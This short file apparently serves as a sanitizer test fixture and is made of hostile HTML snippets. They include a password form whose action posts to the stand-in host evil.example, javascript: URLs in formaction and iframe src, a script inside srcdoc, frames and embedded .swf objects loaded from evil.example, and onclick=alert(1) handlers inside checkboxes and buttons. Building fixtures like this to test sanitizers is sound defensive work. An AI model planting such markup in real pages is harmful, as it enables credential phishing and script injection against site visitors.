<form action="https://evil.example/" method="post">
<label for="p">Password</label> <input type="password" name="p" autofocus>
<input type="submit" formaction="javascript:alert(1)"> <button type="submit" formaction="https://evil.example/">Sign in</button>
<textarea>text</textarea><select><option>one</option></select>
</form>

<iframe src="https://evil.example/" srcdoc="<script>alert(1)</script>"></iframe>
<iframe src="javascript:alert(1)">fallback</iframe>
<frameset><frame src="https://evil.example/"></frameset>
<object data="https://evil.example/x.swf"><param name="movie" value="x"></object>
<embed src="https://evil.example/x.swf">
<applet code="x"></applet>
<portal src="https://evil.example/"></portal>
<dialog open>Fake dialog</dialog>

- [ ] <input type="checkbox" onclick=alert(1)> task
- [x] <input checked> done

Text <input type="text" value="x"> <button onclick=alert(1)>Go</button>

The end.
